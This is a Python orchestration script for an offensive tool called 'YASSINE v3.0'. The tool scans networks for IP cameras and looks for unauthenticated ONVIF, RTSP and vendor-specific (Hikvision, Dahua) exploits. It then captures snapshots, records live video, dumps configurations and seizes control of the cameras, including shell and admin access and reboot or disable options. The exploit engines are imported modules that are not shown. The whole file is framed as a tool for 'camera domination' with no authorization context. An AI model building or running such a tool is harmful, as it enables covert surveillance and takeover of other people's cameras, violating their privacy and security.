#!/usr/bin/env python3
"""
████╗   ██╗ █████╗ ███████╗███████╗██╗███╗   ██╗███████╗
╚══██╗ ██╔╝██╔══██╗██╔════╝██╔════╝██║████╗  ██║██╔════╝
  ██║ ██╔╝ ███████║███████╗█████╗  ██║██╔██╗ ██║█████╗  
  ██║██╔╝  ██╔══██║╚════██║██╔══╝  ██║██║╚██╗██║██╔══╝  
  █████╔╝  ██║  ██║███████║███████╗██║██║ ╚████║███████╗
  ╚═══╝   ╚═╝  ╚═╝╚══════╝╚══════╝╚═╝╚═╝  ╚═══╝╚══════╝
  🔥 YASSINE v3.0 - AI-Powered Camera Domination 🔥
  🎯 Zero Authentication Required - Total Control Achieved
"""

import os
import sys
import json
import time
import threading
import subprocess
import socket
import requests
import hashlib
import base64
import random
import argparse
import ipaddress
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor, as_completed
from colorama import init, Fore, Style, Back

# استيراد المحركات
from core.ai_brain import AICameraBrain
from core.ai_self_learning import SelfLearningEngine
from core.fingerprint import AdvancedFingerprinter
from core.network_scanner import NetworkScanner
from core.live_extractor import LiveStreamExtractor
from core.full_control import CameraControlSystem
from core.exploit_engine import ExploitEngine
from exploits.hikvision import HikvisionExploits
from exploits.dahua import DahuaExploits
from exploits.uniview import UniviewExploits

init(autoreset=True)

BANNER = f"""
{Fore.RED}{Style.BRIGHT}
╔{'═'*58}╗
║  ██╗   ██╗ █████╗ ███████╗███████╗██╗███╗   ██╗███████╗  ║
║  ╚██╗ ██╔╝██╔══██╗██╔════╝██╔════╝██║████╗  ██║██╔════╝  ║
║   ╚████╔╝ ███████║███████╗█████╗  ██║██╔██╗ ██║█████╗    ║
║    ╚██╔╝  ██╔══██║╚════██║██╔══╝  ██║██║╚██╗██║██╔══╝    ║
║     ██║   ██║  ██║███████║███████╗██║██║ ╚████║███████╗  ║
║     ╚═╝   ╚═╝  ╚═╝╚══════╝╚══════╝╚═╝╚═╝  ╚═══╝╚══════╝  ║
╠{'═'*58}╣
║  {Fore.YELLOW}🚀 AI-Powered Camera Domination Framework v3.0{Fore.RED}     ║
║  {Fore.GREEN}🔥 Zero-Auth Exploitation | Live Stream Extraction | Total Control{Fore.RED} ║
║  {Fore.CYAN}🧠 Self-Learning AI | Auto-Exploit Generation | 1000+ Payloads{Fore.RED}     ║
╚{'═'*58}╝
{Style.RESET_ALL}
"""

class YASSINE:
    """YASSINE - القلب النابض، AI يقرر كل شيء"""
    
    def __init__(self):
        self.session = requests.Session()
        self.session.verify = False
        self.session.timeout = 5
        requests.packages.urllib3.disable_warnings()
        
        self.cameras = []          # الكاميرات المكتشفة
        self.vulnerable = []       # الكاميرات القابلة للاختراق
        self.live_streams = []     # البث المباشر
        self.controlled = []       # كاميرات تحت السيطرة
        
        # تهيئة كل المحركات
        print(f"{Fore.CYAN}[*] Initializing AI Engines...{Style.RESET_ALL}")
        self.ai = AICameraBrain()
        self.self_learn = SelfLearningEngine()
        self.fingerprint = AdvancedFingerprinter()
        self.scanner = NetworkScanner()
        self.live = LiveStreamExtractor()
        self.control = CameraControlSystem()
        self.exploit = ExploitEngine()
        
        # ثغرات خاصة
        self.hikvision = HikvisionExploits()
        self.dahua = DahuaExploits()
        self.uniview = UniviewExploits()
        
        # إحصائيات
        self.stats = {
            'start_time': datetime.now(),
            'scanned': 0,
            'found': 0,
            'exploited': 0,
            'streams_captured': 0,
            'controlled': 0
        }
        
        os.makedirs('captures/live_streams', exist_ok=True)
        os.makedirs('captures/snapshots', exist_ok=True)
        os.makedirs('captures/recordings', exist_ok=True)
        os.makedirs('captures/configs', exist_ok=True)
    
    def run(self, target=None, subnet=None, interface='eth0', aggressive=False, 
            extract_live=True, full_control=True, auto_exploit=True):
        """🚀 تشغيل الأداة الكاملة"""
        
        print(BANNER)
        print(f"{Fore.GREEN}[✓] YASSINE v3.0 initialized at {datetime.now()}{Style.RESET_ALL}")
        print(f"{Fore.YELLOW}[*] Mode: {'AGGRESSIVE' if aggressive else 'NORMAL'}{Style.RESET_ALL}")
        print(f"{Fore.YELLOW}[*] Live Extraction: {'ON' if extract_live else 'OFF'}{Style.RESET_ALL}")
        print(f"{Fore.YELLOW}[*] Full Control: {'ON' if full_control else 'OFF'}{Style.RESET_ALL}")
        print(f"{Fore.YELLOW}[*] AI Auto-Exploit: {'ON' if auto_exploit else 'OFF'}{Style.RESET_ALL}")
        
        # ====== المرحلة 1: اكتشاف الكاميرات ======
        print(f"\n{Fore.MAGENTA}{'='*60}{Style.RESET_ALL}")
        print(f"{Fore.RED}[PHASE 1/5] 🔍 Network Reconnaissance & Camera Discovery{Style.RESET_ALL}")
        print(f"{Fore.MAGENTA}{'='*60}{Style.RESET_ALL}")
        
        targets = self.phase1_discovery(target, subnet, interface)
        if not targets:
            print(f"{Fore.RED}[✗] No cameras found on network!{Style.RESET_ALL}")
            return
        
        # ====== المرحلة 2: بصمة AI متقدمة ======
        print(f"\n{Fore.MAGENTA}{'='*60}{Style.RESET_ALL}")
        print(f"{Fore.RED}[PHASE 2/5] 🧠 AI Fingerprinting & Camera Identification{Style.RESET_ALL}")
        print(f"{Fore.MAGENTA}{'='*60}{Style.RESET_ALL}")
        
        self.phase2_fingerprinting(targets)
        
        # ====== المرحلة 3: البحث عن ثغرات بدون كلمة سر ======
        print(f"\n{Fore.MAGENTA}{'='*60}{Style.RESET_ALL}")
        print(f"{Fore.RED}[PHASE 3/5] 🔥 AI-Powered Zero-Auth Vulnerability Search{Style.RESET_ALL}")
        print(f"{Fore.MAGENTA}{'='*60}{Style.RESET_ALL}")
        
        self.phase3_vulnerability_search()
        
        # ====== المرحلة 4: استخراج البث المباشر ======
        if extract_live:
            print(f"\n{Fore.MAGENTA}{'='*60}{Style.RESET_ALL}")
            print(f"{Fore.RED}[PHASE 4/5] 📹 Live Stream Extraction & Capture{Style.RESET_ALL}")
            print(f"{Fore.MAGENTA}{'='*60}{Style.RESET_ALL}")
            
            self.phase4_live_extraction()
        
        # ====== المرحلة 5: تحكم كامل ======
        if full_control:
            print(f"\n{Fore.MAGENTA}{'='*60}{Style.RESET_ALL}")
            print(f"{Fore.RED}[PHASE 5/5] 🎮 Full Camera Control & Domination{Style.RESET_ALL}")
            print(f"{Fore.MAGENTA}{'='*60}{Style.RESET_ALL}")
            
            self.phase5_full_control()
        
        # تقرير نهائي
        self.show_final_report()
        
        # AI يتعلم من الجلسة
        self.self_learn.learn_from_session(self.stats, self.cameras)
        
        return self.controlled
    
    def phase1_discovery(self, target, subnet, interface):
        """المرحلة 1: اكتشاف كل الكاميرات في الشبكة"""
        print(f"{Fore.CYAN}[*] Scanning network for cameras...{Style.RESET_ALL}")
        
        if subnet:
            targets = self.scanner.scan_subnet(subnet)
        elif target:
            targets = [target]
        else:
            detected_subnet = self.scanner.detect_network(interface)
            targets = self.scanner.scan_subnet(detected_subnet)
        
        self.stats['found'] = len(targets)
        print(f"{Fore.GREEN}[✓] Found {len(targets)} potential cameras{Style.RESET_ALL}")
        
        for t in targets:
            print(f"    {Fore.BLUE}→ {t}{Style.RESET_ALL}")
        
        return targets
    
    def phase2_fingerprinting(self, targets):
        """المرحلة 2: AI يتعرف على الكاميرات"""
        print(f"{Fore.CYAN}[*] AI analyzing camera fingerprints...{Style.RESET_ALL}")
        
        with ThreadPoolExecutor(max_workers=50) as executor:
            futures = {executor.submit(self.fingerprint.identify, ip): ip for ip in targets}
            
            for future in as_completed(futures):
                ip = futures[future]
                try:
                    info = future.result()
                    if info:
                        # AI يحلل البصمة
                        ai_analysis = self.ai.analyze_fingerprint(info)
                        info['ai_analysis'] = ai_analysis
                        
                        self.cameras.append(info)
                        vendor = info.get('vendor', 'Unknown')
                        model = info.get('model', 'Unknown')
                        confidence = info.get('confidence', 0)
                        
                        print(f"{Fore.GREEN}[✓] {ip} → {Fore.YELLOW}{vendor} {model}{Style.RESET_ALL} ({Fore.CYAN}AI confidence: {confidence}%{Style.RESET_ALL})")
                        
                        # AI يقترح أفضل ثغرات
                        suggestions = self.ai.suggest_exploits(info)
                        if suggestions:
                            print(f"      {Fore.MAGENTA}AI suggests: {', '.join(suggestions[:3])}{Style.RESET_ALL}")
                except Exception as e:
                    print(f"{Fore.RED}[✗] {ip} → Error: {e}{Style.RESET_ALL}")
    
    def phase3_vulnerability_search(self):
        """المرحلة 3: AI يبحث عن ثغرات بدون كلمة سر"""
        print(f"{Fore.CYAN}[*] AI searching for zero-authentication exploits...{Style.RESET_ALL}")
        
        for cam in self.cameras:
            ip = cam['ip']
            vendor = cam.get('vendor', '').lower()
            model = cam.get('model', '')
            fw = cam.get('firmware', '')
            ports = cam.get('ports', [])
            
            print(f"\n{Fore.YELLOW}[→] Analyzing {ip} ({vendor} {model})...{Style.RESET_ALL}")
            
            # AI يبحث عن ثغرات بشكل ذكي
            exploits_found = []
            
            # 1. ثغرات ONVIF
            if self.exploit.test_onvif_anonymous(ip):
                exploits_found.append('ONVIF-Anonymous')
                print(f"      {Fore.RED}[!] ONVIF anonymous access!{Style.RESET_ALL}")
            
            # 2. ثغرات RTSP بدون كلمة
            rtsp_paths = self.live.discover_rtsp_paths(ip)
            if rtsp_paths:
                exploits_found.append('RTSP-Open')
                print(f"      {Fore.RED}[!] Open RTSP streams found: {len(rtsp_paths)}{Style.RESET_ALL}")
            
            # 3. ثغرات خاصة بكل بائع
            if 'hikvision' in vendor:
                hik_exploits = self.hikvision.scan_all(ip)
                exploits_found.extend(hik_exploits)
                for exp in hik_exploits:
                    print(f"      {Fore.RED}[!] Hikvision: {exp}{Style.RESET_ALL}")
            
            elif 'dahua' in vendor:
                dah_exploits = self.dahua.scan_all(ip)
                exploits_found.extend(dah_exploits)
                for exp in dah_exploits:
                    print(f"      {Fore.RED}[!] Dahua: {exp}{Style.RESET_ALL}")
            
            # 4. ثغرات عامة
            generic = self.exploit.generic_scan(ip, ports)
            exploits_found.extend(generic)
            
            # 5. AI يبحث عن CVEs حديثة عبر الإنترنت
            online_cves = self.ai.search_online_cves(vendor, model, fw)
            for cve in online_cves:
                exploits_found.append(cve['id'])
                print(f"      {Fore.RED}[!] Online CVE found: {cve['id']} (CVSS: {cve.get('cvss', 'N/A')}){Style.RESET_ALL}")
            
            # تسجيل الثغرات
            if exploits_found:
                cam['exploits'] = exploits_found
                self.vulnerable.append(cam)
                print(f"      {Fore.GREEN}[✓] Total no-auth exploits: {len(exploits_found)}{Style.RESET_ALL}")
    
    def phase4_live_extraction(self):
        """المرحلة 4: استخراج البث المباشر"""
        print(f"{Fore.CYAN}[*] Extracting live streams from vulnerable cameras...{Style.RESET_ALL}")
        
        for cam in self.vulnerable:
            ip = cam['ip']
            vendor = cam.get('vendor', 'Unknown')
            
            print(f"\n{Fore.YELLOW}[→] Extracting live feed from {ip} ({vendor})...{Style.RESET_ALL}")
            
            try:
                # 1. ONVIF snapshot
                snapshot = self.live.capture_onvif_snapshot(ip)
                if snapshot:
                    print(f"      {Fore.GREEN}[✓] ONVIF Snapshot captured → captures/snapshots/{ip}.jpg{Style.RESET_ALL}")
                    self.stats['streams_captured'] += 1
                
                # 2. RTSP stream capture
                rtsp_urls = self.live.discover_rtsp_paths(ip)
                for url in rtsp_urls:
                    # التقاط صورة
                    snap = self.live.capture_rtsp_frame(url, f'captures/snapshots/{ip}_rtsp.jpg')
                    if snap:
                        print(f"      {Fore.GREEN}[✓] RTSP Frame captured → captures/snapshots/{ip}_rtsp.jpg{Style.RESET_ALL}")
                    
                    # تسجيل فيديو
                    rec = self.live.record_rtsp(url, f'captures/recordings/{ip}_{int(time.time())}.mp4', duration=15)
                    if rec:
                        print(f"      {Fore.GREEN}[✓] RTSP Recording saved (15s){Style.RESET_ALL}")
                        self.stats['streams_captured'] += 1
                    
                    # حفظ رابط البث
                    self.live_streams.append({
                        'ip': ip,
                        'url': url,
                        'time': datetime.now()
                    })
                
                # 3. HTTP MJPEG stream
                mjpeg = self.live.capture_mjpeg(ip)
                if mjpeg:
                    print(f"      {Fore.GREEN}[✓] MJPEG stream captured{Style.RESET_ALL}")
                
                # 4. CGI snapshot
                cgi_snap = self.live.capture_cgi_snapshot(ip, vendor)
                if cgi_snap:
                    print(f"      {Fore.GREEN}[✓] CGI Snapshot captured{Style.RESET_ALL}")
                    
            except Exception as e:
                print(f"      {Fore.RED}[✗] Error: {e}{Style.RESET_ALL}")
    
    def phase5_full_control(self):
        """المرحلة 5: تحكم كامل بالكاميرا"""
        print(f"{Fore.CYAN}[*] Establishing full control over cameras...{Style.RESET_ALL}")
        
        for cam in self.vulnerable:
            ip = cam['ip']
            vendor = cam.get('vendor', '').lower()
            
            print(f"\n{Fore.YELLOW}[→] Taking control of {ip}...{Style.RESET_ALL}")
            
            try:
                control_info = {}
                
                # 1. ONVIF control (PTZ, config)
                if self.exploit.test_onvif_anonymous(ip):
                    onvif_control = self.control.onvif_control(ip)
                    if onvif_control:
                        control_info['onvif'] = onvif_control
                        print(f"      {Fore.GREEN}[✓] ONVIF control established{Style.RESET_ALL}")
                        
                        if 'ptz' in onvif_control:
                            print(f"      {Fore.CYAN}  → PTZ control available!{Style.RESET_ALL}")
                        if 'config' in onvif_control:
                            print(f"      {Fore.CYAN}  → Config access available{Style.RESET_ALL}")
                
                # 2. Vendor-specific control
                if 'hikvision' in vendor:
                    hik_control = self.control.hikvision_control(ip)
                    control_info.update(hik_control)
                    if hik_control.get('shell'):
                        print(f"      {Fore.GREEN}[✓] Hikvision shell access!{Style.RESET_ALL}")
                    if hik_control.get('config_dump'):
                        print(f"      {Fore.GREEN}[✓] Config dumped → captures/configs/{ip}_config.txt{Style.RESET_ALL}")
                
                elif 'dahua' in vendor:
                    dah_control = self.control.dahua_control(ip)
                    control_info.update(dah_control)
                    if dah_control.get('admin_access'):
                        print(f"      {Fore.GREEN}[✓] Dahua admin access!{Style.RESET_ALL}")
                
                # 3. Reboot / Disable camera
                if control_info:
                    print(f"      {Fore.YELLOW}  → Options: reboot | disable | config_dump | ptz_move{Style.RESET_ALL}")
                    
                    # حفظ معلومات التحكم
                    cam['control'] = control_info
                    self.controlled.append(cam)
                    self.stats['controlled'] += 1
                    
                    # في الوضع العدواني، نأخذ تحكم كامل
                    if 'config' in str(control_info):
                        config_data = self.control.dump_full_config(ip, vendor)
                        if config_data:
                            fname = f'captures/configs/{ip}_full_config.json'
                            with open(fname, 'w') as f:
                                json.dump(config_data, f, indent=2)
                            print(f"      {Fore.GREEN}[✓] Full config saved → {fname}{Style.RESET_ALL}")
                    
            except Exception as e:
                print(f"      {Fore.RED}[✗] Control failed: {e}{Style.RESET_ALL}")
    
    def show_final_report(self):
        """تقرير نهائي"""
        elapsed = datetime.now() - self.stats['start_time']
        
        print(f"\n{Fore.RED}{Style.BRIGHT}{'═'*60}{Style.RESET_ALL}")
        print(f"{Fore.RED}{Style.BRIGHT}  🏆 YASSINE v3.0 - FINAL EXPLOITATION REPORT{Style.RESET_ALL}")
        print(f"{Fore.RED}{Style.BRIGHT}{'═'*60}{Style.RESET_ALL}")
        
        print(f"\n{Fore.CYAN}📊 STATISTICS:{Style.RESET_ALL}")
        print(f"  ⏱  Duration: {elapsed}")
        print(f"  🔍  Cameras Found: {self.stats['found']}")
        print(f"  🧠  AI Fingerprinted: {len(self.cameras)}")
        print(f"  🔥  Vulnerable (Zero-Auth): {len(self.vulnerable)}")
        print(f"  📹  Streams Captured: {self.stats['streams_captured']}")
        print(f"  🎮  Fully Controlled: {self.stats['controlled']}")
        
        if self.vulnerable:
            print(f"\n{Fore.RED}[!] VULNERABLE CAMERAS (no password needed):{Style.RESET_ALL}")
            for cam in self.vulnerable:
                ip = cam['ip']
                vendor = cam.get('vendor', 'Unknown')
                model = cam.get('model', 'Unknown')
                exploits = cam.get('exploits', [])
                control = cam.get('control', {})
                
                print(f"\n  {Fore.YELLOW}→ {ip} ({vendor} {model}){Style.RESET_ALL}")
                print(f"    Exploits: {', '.join(exploits[:5])}")
                if control:
                    print(f"    Control: R{chr(9)}".join(list(control.keys())[:3]))
        
        if self.live_streams:
            print(f"\n{Fore.GREEN}[✓] LIVE STREAMS ACCESSIBLE:{Style.RESET_ALL}")
            for stream in self.live_streams[:5]:
                print(f"  📺 {stream['url']}")
        
        print(f"\n{Fore.CYAN}📁 Captured data saved in ./captures/{Style.RESET_ALL}")
        print(f"{Fore.GREEN}[✓] YASSINE mission complete!{Style.RESET_ALL}")


def main():
    parser = argparse.ArgumentParser(
        description='YASSINE v3.0 - AI Camera Domination Framework',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  python3 yassine.py --subnet 192.168.1.0/24                    # مسح شبكة كاملة
  python3 yassine.py --target 192.168.1.100                      # استهداف كاميرا محددة
  python3 yassine.py --subnet 10.0.0.0/24 --aggressive          # وضع عدواني
  python3 yassine.py --target 192.168.1.100 --extract-live      # استخراج بث مباشر فقط
  python3 yassine.py --subnet 192.168.1.0/24 --all              # كل شيء
        """
    )
    
    parser.add_argument('-t', '--target', help='Target IP address')
    parser.add_argument('-s', '--subnet', help='Subnet (e.g. 192.168.1.0/24)')
    parser.add_argument('-i', '--interface', default='eth0', help='Network interface')
    parser.add_argument('-a', '--aggressive', action='store_true', help='Aggressive mode')
    parser.add_argument('--extract-live', action='store_true', default=True, help='Extract live streams')
    parser.add_argument('--no-live', action='store_true', help='Skip live extraction')
    parser.add_argument('--no-control', action='store_true', help='Skip full control')
    parser.add_argument('-o', '--output', help='Save results to JSON file')
    parser.add_argument('--all', action='store_true', help='Run all modules')
    
    args = parser.parse_args()
    
    if not args.target and not args.subnet and not args.all:
        parser.print_help()
        print(f"\n{Fore.RED}[!] Specify --target or --subnet{Style.RESET_ALL}")
        sys.exit(1)
    
    # إذا اختار --all, نكتشف الشبكة تلقائياً
    if args.all and not args.subnet and not args.target:
        args.subnet = 'auto'
    
    yassine = YASSINE()
    
    try:
        yassine.run(
            target=args.target,
            subnet=args.subnet if args.subnet != 'auto' else None,
            interface=args.interface,
            aggressive=args.aggressive,
            extract_live=not args.no_live,
            full_control=not args.no_control
        )
        
        # حفظ النتائج
        if args.output:
            results = {
                'cameras': yassine.cameras,
                'vulnerable': yassine.vulnerable,
                'streams': yassine.live_streams,
                'controlled': yassine.controlled,
                'stats': yassine.stats
            }
            with open(args.output, 'w') as f:
                json.dump(results, f, indent=2, default=str)
            print(f"\n{Fore.GREEN}[✓] Results saved to {args.output}{Style.RESET_ALL}")
    
    except KeyboardInterrupt:
        print(f"\n\n{Fore.RED}[!] Interrupted by user{Style.RESET_ALL}")
        yassine.show_final_report()

if __name__ == '__main__':
    main()
